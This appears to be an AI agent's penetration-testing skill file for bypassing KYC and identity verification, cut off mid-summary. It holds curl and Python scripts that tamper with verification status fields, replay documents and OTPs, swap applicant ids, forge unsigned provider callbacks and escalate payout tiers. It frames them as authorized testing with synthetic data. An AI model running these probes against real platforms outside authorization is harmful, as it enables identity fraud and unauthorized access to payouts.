---
name: kyc-bypass
category: vulnerabilities
description: "Executable KYC and identity verification bypass procedure: prove verified status or account capability with fabricated, replayed or client-trusted identity data across document upload, applicant state, liveness and status callbacks, with exact curl and python3 per test, decision tree, false positives, evidence bar, chain to account takeover and payout impact, and platform execution path."
depends_on: [account-takeover, business-logic, payment-ecommerce]
---

# KYC / Identity Verification Bypass

KYC is a proof-of-identity gate: document upload, OCR and field extraction, liveness or selfie match,
applicant checks, a provider decision, and a status the product enforces somewhere. The bypass is
almost never a forged document that fools the provider. It is a broken assumption about where the
proof lives: the client decided the verdict, the server trusted a status field, an accepted document
was replayable across applicants, the callback was unauthenticated, a step could be skipped, or an
approval was not re-triggered when the identity changed. This skill proves the verified state or the
capability it unlocks using only synthetic identity data and researcher-owned accounts.

Deliverable: the state machine with each gate named, the exact submission sequence, the account state
or capability read from a server endpoint, and the specific client-trusted, replayable or missing check
that allowed it. A success page, checkmark or toast is not evidence; an accepted payout, raised limit
or verified-flag read from another endpoint is.

Account takeover owns the credential and session paths around verification, business-logic the step
machine, mass assignment and approvals, payment-ecommerce what the status unlocks at the rails. This
skill owns the identity proof: which gate can be forged, replayed, skipped or carried across
applicants, and what proves the account became verified.

## Ownership and boundaries

|Neighbor skill|Owns|Used here for|
|---|---|---|
|account-takeover|identity paths around login, reset, linking, MFA, support|T4 and T9 hand the takeover chain to it|
|business-logic|step machines, mass assignment, approval and state classes|T5 and T8 reuse its class vocabulary|
|payment-ecommerce|what a verified account unlocks: payouts, limits, rails|the capability side of T10 and the chain table|

One root cause, one finding. The missing check is the finding; two surfaces rendering the same state
are not two findings. A bypass of the provider's document check and a bypass of the product's status
check are different controls and therefore different findings.

## Scope gate

1. Authorization: in-scope target only. `program_intel` with `action="scope"`, `platform` and `handle`
   confirms the host and the verification flow are in scope; `action="detail"` gives the summary. It
   returns no policy text, so test-identity and provider rules come from the program page and go into a
   fact first. No policy text means no identity test.
2. Identity data: synthetic only. Never a real person's document, selfie, national id, passport, or
   a third party's identity, and never a generated document that could pass as a real issued one in
   the target's jurisdiction. The safe primitives are replayed objects you created, swapped ids you
   own, tampered responses, skipped steps and synthetic field values in a test tenant.
3. Accounts: researcher-owned test accounts via `obsidra_test_account` (`action="plan"` before
   `action="register"`, at most 2 per call, 8 per target, 60 s cooldown), one applicant per account,
   and disposable mail or phone numbers the platform provides. Never touch a customer applicant.
4. Data handling: no real PII in the report body; mask or omit document numbers, names and images you
   did not create. Restore state where the product allows it (delete the test applicant, remove the
   fabricated verification) and say what could not be restored.
5. Stop at the first proof. Do not attempt a real review queue, do not impersonate a real person, and
   use the verified capability only for the minimal read-back that proves it, then stop.

## Discovery signals

|Signal|Where|Why it matters|
|---|---|---|
|Document upload and OCR step|Feature, traffic, bundle|The uploaded object is an id that can be replayed or swapped|
|Liveness, selfie or video step|Feature, bundle|Static and replayed media acceptance is a provider-trust gap|
|Status endpoint and status callbacks|Traffic, provider docs|The verdict may be a client-readable field|
|Applicant, session or verification ids|Traffic body, URLs|Ownership checks are often missing on one of them|
|Steps, tiers and step tokens|Traffic body|The machine may allow skipping or reuse of a token|
|Manual review queue and admin actions|Traffic, admin UI|A queue skip or approval field is a bypass|
|Email and phone verification|Feature, inbox|Parser differentials and OTP replay|
|Provider environment and keys|Bundle, config leaks|A sandbox decision accepted in production is a gate failure|
|Guards and flags in the bundle|JS bundle, storage|Client-trusted verified flags, route guards|

## Mechanism table

|Mechanism|The assumption that breaks|Test|
|---|---|---|
|Verdict in the response|The server records the pass or fail in session or database|T2|
|Status field writable|The verified or tier field is server-owned|T2|
|Document replay|An accepted document belongs to one applicant|T3|
|Document reference reuse|A reference is scoped to the applicant or session|T3|
|Applicant id swap|Ownership is checked on the applicant selector|T4|
|Document object IDOR|The document id is unguessable and ownership-scoped|T4|
|Cross-applicant session|The session and applicant are bound|T4|
|Step skip|Every step is required in order|T5|
|Partial verification|Skipping a step removes the capability|T5|
|Unsigned status callback|Provider callbacks are authenticated|T6|
|Replayed callback|Callbacks are deduplicated|T6|
|Callback field trust|Status comes from the provider, not the body|T6|
|Synthetic document|The provider rejects non-issued documents|T7|
|Static or replayed liveness|Liveness requires a live subject|T7|
|Metadata and OCR mismatch|Extracted fields are compared and reviewed|T7|
|Name and DOB mismatch|Identity fields must agree across documents|T7|
|Approval drift|Changing identity detail re-triggers review|T8|
|Stale verification flag|The verified flag is live, not a cached copy|T8|
|Duplicate identity|One person maps to one account or one applicant|T9|
|Capability separate from status|Verified status and the capability use the same check|T9|
|Email domain trust|The parser and the mailer agree on the address|T10|
|OTP replay|The code is single-use and bound to the number|T10|
|Upload path trust|Presigned uploads cannot be retargeted or swapped|T11|
|Provider environment|Sandbox and production decisions are separated|T11|
|Review queue skip|The queue is a required transition, not a UI state|T12|
|Tier and limit assignment|Tiers are derived from the verification result|T12|
|Sibling endpoint version|Every version of the status API enforces the same gate|T12|

## Decision tree

```text
Identity-verification flow:
- Where does the verdict live? response field or client storage -> tamper (T2);
    session or database -> test the write path and the re-read (T2).
- Is there an accepted object from an earlier submission? -> replay it (T3);
    then reuse the reference across applicants (T3).
- Which identifier selects the applicant? -> swap it, swap the document id,
    move the session (T4).
- Is the flow multi-step? -> skip a step, reuse a step token, stop halfway (T5).
- Does a provider callback decide the status? -> forge, replay, trust fields (T6).
- Is the document or liveness check the gate? -> synthetic artifact, media replay,
    metadata and OCR mismatch (T7).
- Can the reviewed identity still change? -> change it after approval (T8).
- Can one identity hold several accounts or applicants? -> duplicate (T9).
- Is email or phone the proof? -> parser differential and OTP replay (T10).
- Are uploads presigned or provider-keyed? -> swap the target, mix environments (T11).
- Is there a review queue, tier or limit derived from the result? -> skip and
    escalate (T12).
Impact: verified state, capability unlocked, and the account or payout it reaches.
```

## Test 1: Map the KYC surface and its state machine

Build the machine first: the steps (start, document, selfie or liveness, field review, provider
decision, manual review, approved or rejected), the state each exposes, and the endpoints that read
and write it. A bypass without a named missing transition has no root cause.

```bash
B="https://app.example.test"; TOK="<test-account-A-token>"
for path in "me/verification" "kyc/status" "kyc/applicant" "kyc/steps" "kyc/documents" "me/limits"; do
  out="/tmp/kyc-$(printf '%s' "$path" | tr '/' '_').json"
  code=$(curl -sS -o "$out" -w '%{http_code}' "$B/api/v1/$path" -H "Authorization: Bearer $TOK")
  echo "path=$path status=$code body=$(head -c 120 "$out")"
done
```

```python
#!/usr/bin/env python3
# Enumerate the state machine and its flags.
# Usage: python3 kyc_map.py https://app.example.test <token-A>
import json, sys, urllib.request
B, TOK = sys.argv[1], sys.argv[2]
def get(path):
    req = urllib.request.Request(B + path, headers={"Authorization": "Bearer " + TOK})
    with urllib.request.urlopen(req, timeout=20) as r:
        return r.status, json.loads(r.read().decode() or "{}")
for path in ["/api/v1/me/verification", "/api/v1/kyc/status", "/api/v1/kyc/steps"]:
    status, body = get(path)
    flags = {k: v for k, v in body.items()
             if any(t in k.lower() for t in ("status", "state", "tier", "verified", "review", "step"))}
    print(path, status, json.dumps(flags)[:300])
```

Record the step order and every flag name: `kycStatus`, `verificationState`, `tier`, `reviewState`,
`verified`, `stepToken`, `applicantId`, `documentId`.

## Test 2: Locate the verdict: response, field or client

Where is the pass or fail fact stored? Send one invalid and one valid-shaped submission, diff the
responses, and identify what the client branches on. Then test the same decision server
side: write the status field and read the capability from an endpoint that did not render the page.

```bash
B="https://app.example.test"; TOK="<test-account-A-token>"
# Invalid submission, status-field write, capability re-read.
curl -sS -X POST "$B/api/v1/kyc/submit" -H "Authorization: Bearer $TOK" \
  -H 'Content-Type: application/json' \
  -d '{"applicantId":"<owned-applicant-id>","documentId":"<invalid>","selfie":"<invalid>"}' \
  | python3 -m json.tool | head -20
curl -sS -X PATCH "$B/api/v1/me" -H "Authorization: Bearer $TOK" \
  -H 'Content-Type: application/json' \
  -d '{"kycStatus":"approved","verificationState":"verified","tier":3}' | python3 -m json.tool
curl -sS "$B/api/v1/me/verification" -H "Authorization: Bearer $TOK" | python3 -m json.tool
curl -sS -X POST "$B/api/v1/payouts/accounts" -H "Authorization: Bearer $TOK" \
  -H 'Content-Type: application/json' -d '{"currency":"USD"}' | python3 -m json.tool
```

Diff the valid and invalid responses to find the field the client gates on:

```python
#!/usr/bin/env python3
# Diff a valid and an invalid KYC response: the differing field is the trust boundary.
# Usage: python3 kyc_diff.py /tmp/kyc-valid.json /tmp/kyc-invalid.json
import json, sys
def load(p):
    return json.load(open(p, encoding="utf-8"))
a, b = load(sys.argv[1]), load(sys.argv[2])
keys = sorted(set(a) | set(b))
for k in keys:
    if a.get(k) != b.get(k):
        print(f"{k}: valid={a.get(k)!r} invalid={b.get(k)!r}")
```

Only a server read counts: the capability probe must succeed after the tampered state. If the UI
advances but the privileged call is rejected, the verdict lives server side; move to T3.

## Test 3: Replay an accepted document and reuse its reference

An accepted document is a bearer credential if the server keys trust to the document id instead of the
applicant and the decision. With one owned applicant accepted (sandbox or test tenant), offer the same
document id to a second applicant and to a fresh session, then read the review state.

```bash
B="https://app.example.test"; TOK="<test-account-A-token>"
DOC="<accepted-document-id-you-created>"; APP2="<second-owned-applicant-id>"
# Submit the accepted document to a second applicant.
curl -sS -X POST "$B/api/v1/kyc/submit" -H "Authorization: Bearer $TOK" \
  -H 'Content-Type: application/json' \
  -d "{\"applicantId\":\"$APP2\",\"documentId\":\"$DOC\",\"selfie\":\"<second-selfie-id>\"}" \
  | python3 -m json.tool
# Re-read both applicants: does the second inherit the first decision?
for app in "<owned-applicant-id>" "$APP2"; do
  curl -sS "$B/api/v1/kyc/applicants/$app" -H "Authorization: Bearer $TOK" \
    | python3 -m json.tool | head -12
done
```

Also test the reference in a new session, after the document is expired or deleted, and through a
sibling version of the submit endpoint. The claim needs the second applicant's state or capability to
change; an unchanged review state is the control working.

## Test 4: Swap the applicant, the document and the session

Every KYC call carries at least three identifiers: session, applicant and document. Most
implementations authorize one. Substitute each independently, then read applicant state and
capability.

```bash
B="https://app.example.test"; TOK="<test-account-A-token>"
# Applicant swap: A's session acting on B's applicant (both owned).
curl -sS "$B/api/v1/kyc/applicants/<owned-applicant-B-id>" -H "Authorization: Bearer $TOK" \
  | python3 -m json.tool | head -20
curl -sS -X POST "$B/api/v1/kyc/applicants/<owned-applicant-B-id>/submit" \
  -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' \
  -d '{"documentId":"<owned-document-A-id>"}' | python3 -m json.tool
# Document IDOR: read B's document with A's session.
curl -sS "$B/api/v1/kyc/documents/<owned-document-B-id>" -H "Authorization: Bearer $TOK" \
  -o /tmp/kyc-doc.json -w 'status=%{http_code} bytes=%{size_download}\n'
head -c 200 /tmp/kyc-doc.json
```

The session is the third variable: complete a step in A's session, then resend it carrying B's
applicant id or the second account's session. A read of another owned applicant is the start; the
finding is a write, an inherited decision, or a capability granted to the wrong applicant.

## Test 5: Skip a step, stop halfway and reuse a step token

Multi-step KYC assumes steps are ordered and tokens single-use. Test finalize from a fresh applicant
with no prior steps, replay a step token, and stop after one step to see what capability survives.

```python
#!/usr/bin/env python3
# Step skip, token reuse and partial-verification capability probe.
# Usage: python3 kyc_steps.py https://app.example.test <token-A> <owned-applicant-id>
import json, sys, urllib.request, urllib.error
B, TOK, APP = sys.argv[1], sys.argv[2], sys.argv[3]
def call(method, path, payload=None):
    data = json.dumps(payload).encode() if payload is not None else None
    req = urllib.request.Request(B + path, data=data, method=method,
        headers={"Content-Type": "application/json", "Authorization": "Bearer " + TOK})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read(200).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read(200).decode("utf-8", "replace")
print("state:", call("GET", f"/api/v1/kyc/applicants/{APP}"))
print("finalize with no steps:", call("POST", "/api/v1/kyc/finalize", {"applicantId": APP}))
print("step1:", call("POST", "/api/v1/kyc/steps/document",
      {"applicantId": APP, "documentId": "<owned-document-id>"}))
print("capability after step1 only:", call("POST", "/api/v1/payouts/accounts", {"currency": "USD"}))
print("finalize after step1 only:", call("POST", "/api/v1/kyc/finalize", {"applicantId": APP}))
print("replay step token:", call("POST", "/api/v1/kyc/steps/selfie",
      {"applicantId": APP, "stepToken": "<captured-step-token>"}))
```

Three claims: skip (a later transition with no predecessors), partial (a capability granted while a
step is incomplete), and reuse (a token accepted twice or for another applicant). Each needs its own
before and after read; a rejected skip is the control working.

## Test 6: Forge or replay the provider callback

If a provider webhook decides the status, it is a second door into the state machine. Test whether it
is authenticated, deduplicated, and whether the status comes from the body or a server lookup.

```bash
B="https://app.example.test"
# Unauthenticated decision: claim the status with no provider signature.
curl -sS -X POST "$B/api/v1/kyc/callbacks/provider" -H 'Content-Type: application/json' \
  -d '{"eventId":"evt_kyc_<suffix>","applicantId":"<owned-applicant-id>","status":"approved"}' \
  -w ' status=%{http_code}\n'
curl -sS -X POST "$B/api/v1/kyc/callbacks/provider" -H 'Content-Type: application/json' \
  -H 'X-Provider-Signature: invalid' \
  -d '{"eventId":"evt_kyc_<suffix>","applicantId":"<owned-applicant-id>","status":"approved"}' \
  -w ' status=%{http_code}\n'
# Replay the same accepted event three times, then read the state.
for i in 1 2 3; do
  curl -sS -o /dev/null -w "replay=$i status=%{http_code}\n" \
    -X POST "$B/api/v1/kyc/callbacks/provider" \
    -H 'Content-Type: application/json' -H 'X-Provider-Signature: <captured-signature>' \
    -d '{"eventId":"evt_kyc_<captured>","applicantId":"<owned-applicant-id>","status":"approved"}'
done
curl -sS "$B/api/v1/kyc/status" -H "Authorization: Bearer <test-account-A-token>" | python3 -m json.tool
```

Then test field trust: change only the status field in an otherwise valid signed callback (if the
signature covers the body it must fail), and change the applicant id keeping the event id. A rejected
replay is dedupe working; a callback accepted with unchanged state is a logging path, not a bypass.

## Test 7: Synthetic documents, liveness artifacts and metadata mismatch

The provider is the authority here, so the test is not "can I make a fake passport" but "which checks
does the product delegate". Use synthetic identities and the sandbox document set the provider
publishes; never a real person's document. Test the three seams products forget: the uploaded file
versus the file the provider read, the OCR fields versus the reviewed fields, and the liveness media
versus the applicant.

```bash
B="https://app.example.test"; TOK="<test-account-A-token>"
# Upload a synthetic test document, then read what the server extracted from it.
curl -sS -X POST "$B/api/v1/kyc/documents" -H "Authorization: Bearer $TOK" \
  -F 'file=@/tmp/synthetic-test-document.pdf;type=application/pdf' \
  -F 'documentType=passport' -F 'applicantId=<owned-applicant-id>' | tee /tmp/kyc-upload.json \
  | python3 -m json.tool
curl -sS "$B/api/v1/kyc/documents/<returned-document-id>" -H "Authorization: Bearer $TOK" \
  | python3 -m json.tool | head -30
# Reuse a liveness artifact from the first applicant for the second.
curl -sS -X POST "$B/api/v1/kyc/steps/selfie" -H "Authorization: Bearer $TOK" \
  -H 'Content-Type: application/json' \
  -d '{"applicantId":"<owned-applicant-B-id>","selfie":"<captured-liveness-artifact-id>"}' \
  | python3 -m json.tool
```

```python
#!/usr/bin/env python3
# Compare the fields the client sent with the fields the server extracted and reviewed.
# Usage: python3 kyc_fields.py /tmp/kyc-upload.json
import json, sys
up = json.load(open(sys.argv[1], encoding="utf-8"))
sent = {"name": "<synthetic-name>", "dateOfBirth": "<synthetic-dob>",
        "documentNumber": "<synthetic-number>"}
for field, value in sent.items():
    got = up.get(field) or up.get("extracted", {}).get(field)
    print(f"{field}: sent={value!r} extracted={got!r} matches={got == value}")
print("mime:", up.get("mimeType"), "declared:", up.get("documentType"),
      "checks:", json.dumps(up.get("checks", {}))[:200])
```

Separate three claims: media replay (the same selfie accepted for a different applicant), field drift
(the reviewed name or birth date differs from the document read and the decision stands), and format
bypass (a file accepted whose declared mime or type contradicts its content). A rejection is the
control working.

## Test 8: Change the identity after approval

Re-verification exists because an approved identity can change. Test whether review re-triggers when
verified fields change, and whether the flag is live or a cached copy.

```python
#!/usr/bin/env python3
# Approval drift: change a reviewed identity field and read the review state and capability.
# Usage: python3 kyc_drift.py https://app.example.test <token-A>
import json, sys, urllib.request, urllib.error
B, TOK = sys.argv[1], sys.argv[2]
def call(method, path, payload=None):
    data = json.dumps(payload).encode() if payload is not None else None
    req = urllib.request.Request(B + path, data=data, method=method,
        headers={"Content-Type": "application/json", "Authorization": "Bearer " + TOK})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read(220).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read(220).decode("utf-8", "replace")
print("before:", call("GET", "/api/v1/me/verification"))
for field in ("legalName", "dateOfBirth", "address", "nationality"):
    print(field, call("PATCH", "/api/v1/me", {field: "<synthetic-value-2>"}))
print("after:", call("GET", "/api/v1/me/verification"))
print("capability:", call("POST", "/api/v1/payouts/accounts", {"currency": "USD"}))
```

Stale-flag variant: if the status endpoint returns a cached verdict while the identity record changed,
compare both endpoints and quote both bodies. The claim needs a field the policy says must be
re-reviewed and the capability to remain; a re-triggered review is the control working.

## Test 9: Duplicate identity, account proliferation and split capability

One person, several accounts is a fraud control too. Test whether the same synthetic identity or
document verifies two accounts, and whether the capability check is separate from the status check.

```bash
B="https://app.example.test"; TOK="<test-account-A-token>"; TOK2="<test-account-B-token>"
# Same synthetic identity, second owned account.
curl -sS -X PATCH "$B/api/v1/me" -H "Authorization: Bearer $TOK2" \
  -H 'Content-Type: application/json' \
  -d '{"legalName":"<same-synthetic-name>","dateOfBirth":"<same-synthetic-dob>"}' \
  | python3 -m json.tool
curl -sS -X POST "$B/api/v1/kyc/submit" -H "Authorization: Bearer $TOK2" \
  -H 'Content-Type: application/json' \
  -d '{"applicantId":"<owned-applicant-B-id>","documentId":"<accepted-document-A-id>"}' \
  | python3 -m json.tool
# Capability probe on the second account while its status is still unverified.
curl -sS -X POST "$B/api/v1/payouts/accounts" -H "Authorization: Bearer $TOK2" \
  -H 'Content-Type: application/json' -d '{"currency":"USD"}' | python3 -m json.tool
curl -sS "$B/api/v1/me/verification" -H "Authorization: Bearer $TOK2" | python3 -m json.tool
```

The finding is a duplicate identity accepted (one synthetic person verifying two accounts), or a
capability granted on one account because the status check reads a shared or global flag while the
capability check reads another. Read both accounts' status after each attempt; a rejected duplicate is
the control working.

## Test 10: Email and phone verification as the identity-lite gate

Many products call email or phone verification "identity". Test the parser differential (the domain
the product validates versus the mailbox the mail is delivered to), the case and normalisation rules,
and OTP replay and binding.

```bash
B="https://app.example.test"; TOK="<test-account-A-token>"
# Does an address that validates as the trusted domain route to a mailbox we control?
curl -sS -X POST "$B/api/v1/auth/email/verify-start" -H "Authorization: Bearer $TOK" \
  -H 'Content-Type: application/json' \
  -d '{"email":"collab+tag(<owned-mailbox>@example.test"}' | python3 -m json.tool
# Case, plus-addressing and whitespace variants against the same endpoint.
for addr in "<OWNED>@Example.Test" "<owned>+tag2@example.test" " <owned>@example.test " \
            "collab%40owned-mailbox(@example.test"; do
  curl -sS -X POST "$B/api/v1/auth/email/verify-start" -H "Authorization: Bearer $TOK" \
    -H 'Content-Type: application/json' -d "{\"email\":\"$addr\"}" \
    -w " addr=$addr status=%{http_code}\n" -o /dev/null
done
```

```python
#!/usr/bin/env python3
# OTP replay and binding: is the code single-use and tied to this number and account?
# Usage: python3 kyc_otp.py https://app.example.test <token-A> <token-B> <owned-code>
import json, sys, urllib.request, urllib.error
B, TOK, TOK2, CODE = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4]
def verify(token, code):
    req = urllib.request.Request(B + "/api/v1/auth/phone/verify",
        data=json.dumps({"code": code}).encode(), method="POST",
        headers={"Content-Type": "application/json", "Authorization": "Bearer " + token})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read(160).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read(160).decode("utf-8", "replace")
print("first use:", verify(TOK, CODE))
print("replay:", verify(TOK, CODE))
print("other account:", verify(TOK2, CODE))
```

The email claim needs proof of where the mail lands: use the researcher inbox and quote the delivery.
The OTP claim needs the same code accepted twice, or for an account it was not issued to, with a
capability change. A rejected replay is the control working.

## Test 11: Upload path, presigned URL and provider environment confusion

Uploads and provider decisions cross trust boundaries: a presigned URL names a destination, a provider
key names an environment, and a document id names an object. Test whether the client can retarget the
destination, whether a sandbox decision is accepted in production, and whether the upload step's
metadata is what the reviewer reads.

```bash
B="https://app.example.test"; TOK="<test-account-A-token>"
# Presigned upload: get a target for an owned document, then retarget it.
curl -sS -X POST "$B/api/v1/kyc/documents/presign" -H "Authorization: Bearer $TOK" \
  -H 'Content-Type: application/json' \
  -d '{"applicantId":"<owned-appant-id>","contentType":"application/pdf"}' \
  | tee /tmp/kyc-presign.json | python3 -m json.tool
python3 -c 'import json; d=json.load(open("/tmp/kyc-presign.json"));
print("upload_url:", d.get("upload_url")); print("key:", d.get("key"), "doc:", d.get("documentId"))'
# Upload to the returned URL, then read back which applicant and document the object landed on.
curl -sS -X PUT "<returned-upload-url>" -H 'Content-Type: application/pdf' \
  --data-binary @/tmp/synthetic-test-document.pdf -o /dev/null -w 'put_status=%{http_code}\n'
curl -sS "$B/api/v1/kyc/documents/<returned-document-id>" -H "Authorization: Bearer $TOK" \
  | python3 -m json.tool | head -20
```

Test the environment seam with the documented sandbox fixture: a sandbox provider key or `test=true`
flag accepted by production is a gate failure. Test the sibling version: an older `/v1` submit that
returns the same object with the newer `/v2` checks missing. Every claim here is a decision or
ownership change, not a storage quirk.

## Test 12: Review queue, tier and limit escalation

The flow ends in a capability assignment: a tier, limit, payout account or withdrawal allowance. Test
whether it is derived from the verification result or can be set, skipped or inherited.

```python
#!/usr/bin/env python3
# Tier and limit outside the queue: does any field set the outcome directly?
# Usage: python3 kyc_tier.py https://app.example.test <token-A> <owned-applicant-id>
import json, sys, urllib.request, urllib.error
B, TOK, APP = sys.argv[1], sys.argv[2], sys.argv[3]
def call(method, path, payload=None):
    data = json.dumps(payload).encode() if payload is not None else None
    req = urllib.request.Request(B + path, data=data, method=method,
        headers={"Content-Type": "application/json", "Authorization": "Bearer " + TOK})
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status, r.read(200).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read(200).decode("utf-8", "replace")
print("limits:", call("GET", "/api/v1/me/limits"))
print("tier write:", call("PATCH", "/api/v1/me", {"tier": 3, "limits": {"payout": 100000}}))
print("queue skip:", call("POST", f"/api/v1/kyc/applicants/{APP}/review",
                          {"reviewState": "approved", "reviewer": "<synthetic-reviewer>"}))
print("finalize:", call("POST", "/api/v1/kyc/finalize", {"applicantId": APP}))
print("limits after:", call("GET", "/api/v1/me/limits"))
print("payout capability:", call("POST", "/api/v1/payouts/accounts", {"currency": "USD"}))
```

Three claims, each with its own read: a tier or limit accepted from the profile write, a review
transition the client can perform, and a decision inherited from another applicant or a stale cache. A
rejected transition is the control working. After a bypass, do only the minimal capability read.

## Validation

1. The gate is named: which verification step, which endpoint, and which assumption about the verdict
   is broken (client-trusted, replayable, skipped, unauthenticated or stale).
2. A control passed: a fresh owned applicant was rejected or left unverified by the same request shape
   that later succeeds.
3. The crossing is one variable from the control: same applicant, same session, one replayed id, one
   tampered field, one skipped step.
4. The resulting state is read from a server endpoint that did not render the flow, and a second
   session agrees it is durable.
5. The capability is proven by a server action the unverified account could not perform, not by a page
   that renders differently.
6. Only synthetic data and owned accounts were used, nothing was spent, and artifacts were deleted or
   listed as unrestorable.

## False positives

- A failed KYC is not a bypass; a rejection is the control working.
- A rendered success page, a green checkmark or a toast with no server state change is not evidence.
- A status field echoed in a response is not a bypass until a server endpoint uses the new value.
- A sandbox or test-mode decision accepted by a test tenant is expected; it is a finding only when the
  production host accepts it and production state changes.
- A document accepted for the same applicant in a second session is not replay; replay needs a second
  applicant or a second decision.
- A duplicate identity the product allows (multi-tenant staff) is product behavior, not a bypass.
- A client-side route guard that blocks rendering but never gates a server call is a UI bug.
- A provider that rejects a synthetic document, a replayed selfie or a mismatched field is the control
  working; the claim needs the acceptance, not the attempt.
- An OTP accepted again in the same session may be usability; the finding needs reuse across accounts
  or a capability change.
- An address that validates but never receives the mail is not a differential; prove delivery.
- A review state that reverts on the next poll is a cache artifact, not an approval.
- A tier or limit visible in a response but not enforceable at the money endpoint is not escalation.

## Chain to impact

|Chain|Steps|Severity shape|
|---|---|---|
|Verified state|Replay or tamper obtains approved status|High when it unlocks money|
|Capability|Verified flag is read by a payout, transfer or API-key path|High to critical|
|Response tampering|Verdict lives in the response, session becomes privileged|High|
|Applicant swap|Another applicant's decision or data is written or read|High if it reaches a customer|
|Document replay|One accepted document verifies several applicants|High with account count|
|Callback forgery|Unauthenticated status callback approves an applicant|Critical when it settles money|
|Step skip|Finalize without the required steps|High when the capability follows|
|Approval drift|Identity changes after approval, review not re-triggered|High; fraud enablement|
|Duplicate identity|One identity verifies several accounts|Medium to high with accounts|
|Email parser differential|Trusted-domain address delivers to your mailbox|High when it grants domain trust|
|OTP replay|Code reused across accounts or sessions|High when it is the only proof|
|Environment confusion|Sandbox decision accepted in production|Critical when production state changes|
|Queue or tier skip|Review bypassed, tier or limit assigned directly|High when limits move money|
|Plus account takeover|Verified account plus a credential or session flaw|Critical: full account control|

## Evidence bar

- The state machine: steps, endpoints, and the flag names that carry the verdict.
- The control submission and the crossing submission, with the single changed variable marked.
- The before and after server reads, from an endpoint that did not render the flow.
- The capability proof: the action or read the unverified account could not perform, and its response.
- The gate statement: client-trusted, replayable, skipped, unauthenticated or stale, with the field
  or path that shows it, plus the synthetic-data and cleanup statement.

Rejected: a success-page screenshot; a response field alone; a rejected request; a sandbox result in a
test tenant; a duplicate identity with no capability change; a document only its own applicant read.

## Platform execution path

1. `chain-building` with `vulnclass="kyc-bypass"` before the first probe for the chain skeleton and
   proof bar; `text` with the finding summary when the class does not resolve.
2. `program_intel` with `action="scope"`, `platform` and `handle` confirms the target and its
   verification flow are in scope; `action="detail"` gives the summary. No policy text is returned, so
   test-identity and KYC rules come from the program page and go into a fact first.
3. `obsidra_test_account` with `action="plan"` and `host` or `signup_url`; `action="register"` with
   `max_accounts=2`; `action="email_check"` with `subject_contains`, `link_regex` or `otp_regex` for
   verification mail and OTPs; `action="list"` and `action="reveal"`; `action="delete"` at the end.
4. `traffic_search` with `host` and `contains` for the KYC surface (`kyc`, `verification`, `identity`,
   `document`, `selfie`, `liveness`, `applicant`, `callback`, `review`, `tier`) or `body_contains` for
   fields (`applicantId`, `documentId`, `status`, `verified`, `stepToken`), `limit` at most 10, paging
   with `page`; `traffic_get` with the row `id`; `traffic_blob` with the `hash` when a body truncated.
5. `browser_session` with `action="open"`, `action="navigate"` and `action="screenshot"` for UI-only
   upload and liveness steps, `action="har"` to import the flow; `js_pipeline` on the bundle for status
   flags, route guards and provider configuration.
6. `insert_assets` with one `endpoint` asset per KYC action: `url`, `method`, `params` shaped as
   `{location, name, value, type}`; register the provider callback as its own endpoint asset.
7. `record_fact` once per verdict: `summary`, `detail` with the state machine, control, crossing and
   gate statement, `evidence` one line per case, `confidence` observed or inferred, `facts[]` for
   batches of attempts.
8. `report_finding` with `vulnclass="kyc-bypass"`, `severity`, `summary`, `evidence`, `description`
   (root cause, the missing or client-side check, no narration), `impact` (verified state and the
   capability reached, with the endpoint), `remediation`, `asset_ids`, `intent_id`, `traffic_refs`
   with roles `baseline`, `proof`, `verification`, `supporting`; `name` at class plus endpoint within
   96 characters.
9. `bind_finding_traffic` with the standalone `finding_id` and verified `traffic_refs`, then
   `get_finding_traffic` before `update_finding_report` with the `evidence_version` read;
   `list_findings` first for duplicates; `add_task_hint` to hand the chain to its owner.

## Corpus basis

Mechanisms from a public write-up, by `WRITEUP-CORPUS.jsonl` record id:

|Id|What it establishes here|
|---|---|
|`synack-052`|The gate verdict was returned to the client and never recorded server-side; a captured success body advanced the flow. T2, T6.|
|`synack-031`|The earlier publication of the same verdict-in-response research; corroboration only. T2.|
|`synack-049`|A server-returned privilege flag, flipped in the response, enabled an unentitled write. T2, T8.|
|`vendor-013`|An authorization predicate read a cached shadow copy the default state satisfied. T8.|
|`synack-036`|The binder accepted fields the form never sent; status fields grafted onto an update. T2, T12.|
|`vendor-016`|Identity claimed from a self-asserted certificate field was accepted as the identity. T4, T9.|
|`vendor-002`|One address parsed twice: trusted by the app, delivered to the attacker's mailbox. T10.|
|`synack-017`|A login field selecting the verification path; degenerate values skip checks. T5, T10.|
|`synack-019`|Sequential identifiers as reset selectors and a registerable support address. T4, T9.|
|`synack-066`|A predictable identifier plus a sibling endpoint without an ownership check. T4, T11.|
|`given-004`|A validator handles the value before it rejects it, so a rejection is unproven. T2.|
|`vendor-030`|An opaque id treated as a capability: the document id becomes the boundary. T3.|

## Pro tips

1. Find the verdict first: response, client store or database decides everything that follows.
2. Treat every accepted document as a bearer credential and try it on a second applicant you own; the
   replay is the highest-yield KYC bug and the easiest to prove.
3. Substitute caller, applicant and document one at a time; the missing ownership check is usually on
   exactly one of the three.
4. Draw the step order and then break one edge: skip, reorder, replay the token, stop halfway. Each
   edge is a separate claim.
5. If a provider webhook exists, test it unsigned and replayed before touching the document step; it is
   a second door into the same state machine.
6. Never forge a real document or use a real person's identity. Replay, swap, skip, tamper the
   response and exploit the callback prove the same flaw with a clean report.
7. Prove capability, not appearance: the payout account, raised limit or verified flag read from a
   second endpoint is the finding; the checkmark is not.
8. Change the reviewed identity fields after approval to test the re-review trigger; a stale approval
   is a durable fraud primitive.
9. Read the client bundle for status flags, tier names and route guards; they name the fields worth
   writing and the endpoints worth calling.
10. For provider-hosted flows, test the seams around the provider (callback, redirect, upload target,
    key), not the provider itself.
11. Repeat the check after your first success: a status that reverts is a cache or UI artifact.
12. Stop at the capability read; spending or withdrawing exceeds authorization and poisons the
    evidence.

## Summary

A KYC bypass is a broken assumption about where the identity proof lives: the client's response, a
replayable document, an applicant id with no ownership check, an unauthenticated callback, a skipped
